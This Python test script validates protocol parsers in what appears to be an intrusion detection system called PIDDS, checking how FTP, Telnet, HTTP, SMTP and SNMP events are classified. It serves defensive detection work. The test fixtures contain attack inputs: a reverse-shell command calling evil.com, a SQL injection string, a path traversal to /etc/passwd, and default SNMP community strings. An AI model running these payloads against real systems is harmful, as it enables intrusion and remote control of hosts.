print("Phase 2 validation starting...")

from capture.parsers.ftp_parser import FTPParser
from capture.parsers.telnet_parser import TelnetParser
from capture.parsers.http_parser import HTTPParser
from capture.parsers.smtp_parser import SMTPParser
from capture.parsers.snmp_parser import SNMPParser
from capture.core.session import EventType, RiskLevel

errors = []

def check(label, condition, got=None):
    if condition:
        print(f"   OK  {label}")
    else:
        msg = f"   FAIL {label}" + (f" — got {got}" if got else "")
        print(msg)
        errors.append(label)

print("=" * 55)
print("PIDDS Phase 2 — Multi-Protocol Validation")
print("=" * 55)

# FTP
print("\n[1] FTP Parser...")
FTPParser.reset_state()
ftp = FTPParser(dest_ip="10.0.0.1")

s = ftp.parse(b"230 OK", "1.2.3.4", 21340, success=True, username="anonymous")
check("Anonymous login = AUTH_SUCCESS", s.event_type == EventType.AUTH_SUCCESS, s.event_type)
check("Anonymous login = MEDIUM risk", s.risk_level == RiskLevel.MEDIUM, s.risk_level)

for i in range(4):
    s = ftp.parse(b"530 fail", "5.6.7.8", 21000+i, success=False, username="admin")
check("Brute force = BRUTE_FORCE", s.event_type == EventType.BRUTE_FORCE, s.event_type)
check("Brute force = HIGH", s.risk_level == RiskLevel.HIGH, s.risk_level)

s = ftp.parse(b"PORT 192,168,1,1,0,80", "9.9.9.9", 21999, success=False)
check("Bounce attack = PORT_SCAN", s.event_type == EventType.PORT_SCAN, s.event_type)

FTPParser.reset_state()
ftp2 = FTPParser(dest_ip="10.0.0.1")
s = ftp2.parse(b"226 OK", "1.2.3.4", 21500, success=True, username="user", transfer_count=15)
check("Exfiltration = EXFILTRATION", s.event_type == EventType.EXFILTRATION, s.event_type)
check("Exfiltration = CRITICAL", s.risk_level == RiskLevel.CRITICAL, s.risk_level)

# Telnet
print("\n[2] Telnet Parser...")
TelnetParser.reset_state()
telnet = TelnetParser(dest_ip="10.0.0.1")

s = telnet.parse(b"Login incorrect", "2.3.4.5", 23001, success=False, username="admin")
check("Auth failure = AUTH_FAILURE", s.event_type == EventType.AUTH_FAILURE, s.event_type)

s = telnet.parse(b"Welcome", "2.3.4.5", 23002, success=True, username="admin")
check("Cleartext success = AUTH_SUCCESS", s.event_type == EventType.AUTH_SUCCESS, s.event_type)
check("Cleartext success = HIGH", s.risk_level == RiskLevel.HIGH, s.risk_level)

s = telnet.parse(b"bash -i >& /dev/tcp/evil.com/4444 0>&1", "3.4.5.6", 23003, success=True)
check("Command injection = COMMAND_EXECUTED", s.event_type == EventType.COMMAND_EXECUTED, s.event_type)
check("Command injection = CRITICAL", s.risk_level == RiskLevel.CRITICAL, s.risk_level)

# HTTP
print("\n[3] HTTP Parser...")
HTTPParser.reset_state()
http = HTTPParser(dest_ip="10.0.0.1")

s = http.parse(b"", "4.5.6.7", 55000, method="GET", path="/index.html", user_agent="Mozilla/5.0", status_code=200)
check("Normal request = CONNECTION_OPEN", s.event_type == EventType.CONNECTION_OPEN, s.event_type)

s = http.parse(b"", "4.5.6.7", 55001, method="GET", path="/search?q=1' OR 1=1--", user_agent="Mozilla/5.0", status_code=200)
check("SQLi = COMMAND_EXECUTED", s.event_type == EventType.COMMAND_EXECUTED, s.event_type)
check("SQLi = CRITICAL", s.risk_level == RiskLevel.CRITICAL, s.risk_level)

s = http.parse(b"", "4.5.6.7", 55002, method="GET", path="/../../etc/passwd", user_agent="Mozilla/5.0", status_code=404)
check("Dir traversal = COMMAND_EXECUTED", s.event_type == EventType.COMMAND_EXECUTED, s.event_type)
check("Dir traversal = CRITICAL", s.risk_level == RiskLevel.CRITICAL, s.risk_level)

HTTPParser.reset_state()
http2 = HTTPParser(dest_ip="10.0.0.1")
s = http2.parse(b"", "5.6.7.8", 55003, method="GET", path="/", user_agent="nikto/2.1.6", status_code=200)
check("Scanner UA = PORT_SCAN", s.event_type == EventType.PORT_SCAN, s.event_type)
check("Scanner UA = HIGH", s.risk_level == RiskLevel.HIGH, s.risk_level)

s = http2.parse(b"", "5.6.7.8", 55004, method="GET", path="/.env", user_agent="curl/7.68", status_code=404)
check("Sensitive path detected", s.metadata["sensitive_path"] == True, s.metadata["sensitive_path"])

# SMTP
print("\n[4] SMTP Parser...")
SMTPParser.reset_state()
smtp = SMTPParser(dest_ip="10.0.0.1")

s = smtp.parse(b"535 fail", "6.7.8.9", 25001, success=False, username="user@domain.com")
check("Auth failure = AUTH_FAILURE", s.event_type == EventType.AUTH_FAILURE, s.event_type)

for i in range(4):
    s = smtp.parse(b"535 fail", "7.8.9.0", 25100+i, success=False, username=f"user{i}@d.com")
check("Brute force = BRUTE_FORCE", s.event_type == EventType.BRUTE_FORCE, s.event_type)
check("Brute force = HIGH", s.risk_level == RiskLevel.HIGH, s.risk_level)

s = smtp.parse(b"250 OK", "8.9.0.1", 25200, success=True, relay_attempted=True, recipient_count=500)
check("Open relay = EXFILTRATION", s.event_type == EventType.EXFILTRATION, s.event_type)
check("Open relay = CRITICAL", s.risk_level == RiskLevel.CRITICAL, s.risk_level)

s = smtp.parse(b"250 OK", "8.9.0.2", 25201, success=True, sender="attacker@mailinator.com", recipient_count=3)
check("Suspicious sender flagged", s.metadata["suspicious_sender"] == True, s.metadata["suspicious_sender"])

# SNMP
print("\n[5] SNMP Parser...")
SNMPParser.reset_state()
snmp = SNMPParser(dest_ip="10.0.0.1")

s = snmp.parse(b"", "9.0.1.2", 161, success=True, community_string="public", snmp_version=2, oid_count=1)
check("Default community flagged", s.metadata["is_default_community"] == True, s.metadata["is_default_community"])
check("Default community = HIGH", s.risk_level == RiskLevel.HIGH, s.risk_level)

s = snmp.parse(b"", "9.0.1.2", 162, success=True, community_string="public", snmp_version=2, oid_count=15)
check("MIB walking = PORT_SCAN", s.event_type == EventType.PORT_SCAN, s.event_type)

SNMPParser.reset_state()
snmp2 = SNMPParser(dest_ip="10.0.0.1")
for cs in ["public","private","community","manager","admin"]:
    s = snmp2.parse(b"", "10.0.1.2", 163, success=False, community_string=cs, snmp_version=2)
check("Community brute force = BRUTE_FORCE", s.event_type == EventType.BRUTE_FORCE, s.event_type)

SNMPParser.reset_state()
snmp3 = SNMPParser(dest_ip="10.0.0.1")
s = snmp3.parse(b"", "9.0.1.3", 164, success=True, community_string="private", snmp_version=2, is_write=True)
check("SNMP write = COMMAND_EXECUTED", s.event_type == EventType.COMMAND_EXECUTED, s.event_type)
check("SNMP write = CRITICAL", s.risk_level == RiskLevel.CRITICAL, s.risk_level)

# Result
print("\n" + "=" * 55)
if not errors:
    print("ALL PHASE 2 TESTS PASSED")
    print("FTP  Telnet  HTTP  SMTP  SNMP")
    print("Ready for Phase 3 - Behavioral Fingerprinting Engine")
else:
    print(f"FAILED: {len(errors)} test(s)")
    for e in errors:
        print(f"  - {e}")
print("=" * 55)
